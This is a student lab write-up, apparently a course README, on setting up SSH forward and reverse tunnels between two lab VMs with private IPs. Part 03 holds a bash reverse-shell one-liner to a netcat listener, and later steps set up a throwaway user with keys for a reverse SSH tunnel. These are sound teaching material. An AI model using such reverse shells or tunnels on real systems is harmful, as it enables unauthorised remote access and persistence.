# Navigation
## Overview
## Objectives
## Completing the lab
### Part 01 - Setting up the lab
To start this lab, I went to my kali VM and I created an account and set up an environment for my partner by running the commands:

```
# Create a new user
sudo adduser jack

# Install firewalld
sudo apt install firewalld

# Enable and start the firewall
sudo systemctl enable firewalld
sudo systemctl start firewalld

# Restart the firewall
sudo firewall-cmd --reload
```

After doing so, I ran the following commands to remote into the account my partner set up for me, and pull my webpage:

```
# Remote into their VM
ssh isaiah@10.0.17.87


# Pull and unzip the webpage
wget https://github.com/Isaiah-River/upload/raw/refs/heads/main/BensOysterShack.zip
unzip BensOysterShack.zip

# Navigate to the folder I unzipped
cd BensOytserShack

# Read the index.html file
cat index.html
```

I took a screenshot of the output of the `index.html` file for the first part of deliverable 01:

<img width="793" height="640" alt="{E966036C-3DA2-4129-9EF3-34A59A7FC49E}" src="https://github.com/user-attachments/assets/fd0a3199-7eb0-4449-aeb3-fb920a063423" />

Next I started a Python web server with the command `python3 -m http.server 1234`, and then opened a new terminal tab, and attempted to curl my web server, which failed due to the firewall configuration.

### Part 02 - Creating a forward tunnel
With my webpage created, I went to create a forward tunnel. To do so, I ran the command `ssh -N -L 0.0.0.0:9111:10.0.17.87:1234 isaiah@10.0.17.87`. This then allowed for me to curl my own local IP address to return a response from the webserver hosted on the remote host. I took a screenshot for my first deliverable:

<img width="853" height="565" alt="image" src="https://github.com/user-attachments/assets/82165987-615e-49dc-aa16-be19148f8b04" />

### Part 03 - Creating a reverse tunnel
 I opened a new console tab, and started a netcat listener with the command `nc -nvlp 4449`. I then went to other console where I created my webpage, and I connected to this netcat listener with the command `bash -i >&/dev/tcp/10.0.17.78/4449`. I took a screenshot of the process for my second deliverable:

<img width="1010" height="601" alt="image" src="https://github.com/user-attachments/assets/ff53539a-f53b-4785-ba8d-98aeaa1324b9" />

<img width="605" height="320" alt="image" src="https://github.com/user-attachments/assets/d2d5c5d4-c20c-4e06-a6f8-3b7075cb16fa" />


### Part 04 - Creating a throwaway user

Next up, I created a limited user on my VM by running the following commands:

```
# Swap to sudo
sudo su

# Create user
useradd -m -s /usr/bin/bash throwaway

# Set password
passwd throwaway
```

### Part 05 - Creating a keypair on the target

Next I had to create a keypair on the target, to do so I went to my target box, and ran the following commmands:

```
# Create and navigate to throwaway directory
mkdir throwaway
cd throwaway

# Generate an SSH key
ssh-keygen -N "" -C throwaway -f throwaway

# Read the SSH key
cat throwaway.pub
```

Here I copied the public key to transfer it to my authorized keys.

### Transferring throwaway.pub

For this next part, I went back to my local box, and I ran the following commands to add my `throwaway.pub` SSH key to my authorized keys:

```
# Go to the throwaway user, and navigate home
su throwaway
cd ~

# Create and navigate to the .ssh folder
mkdir .ssh
cd .ssh

# Create the authorized keys file 
nano authorized_keys
# Make sure to paste in the public key from earlier.
# Ensure the authorized_keys file looks correct
cat authorized_keys

# Change the necessary permissions 
chmod 700 .
chmod 600 authorized_keys
```

### Part 05 - Connecting back to the Kali01
With my SSH key set up, I was able to run the command `ssh -o StrictHostKeyChecking=no -T -R 7000:localhost:1234 throwaway@10.0.17.78 -i throwaway` on the target box to establish an SSH reverse tunnel. After establishing a connection, I then came to a new terminal, and curled my webpage with the command `curl http://127.0.0.1:7000`. I took a screenshot of these for my third deliverable:

<img width="954" height="236" alt="image" src="https://github.com/user-attachments/assets/00767f46-3e7a-486c-80e2-e7c4d8b1f66f" />
<img width="891" height="581" alt="image" src="https://github.com/user-attachments/assets/cf75e7cf-8f84-40cd-bbbd-3b5a5e67fd98" />
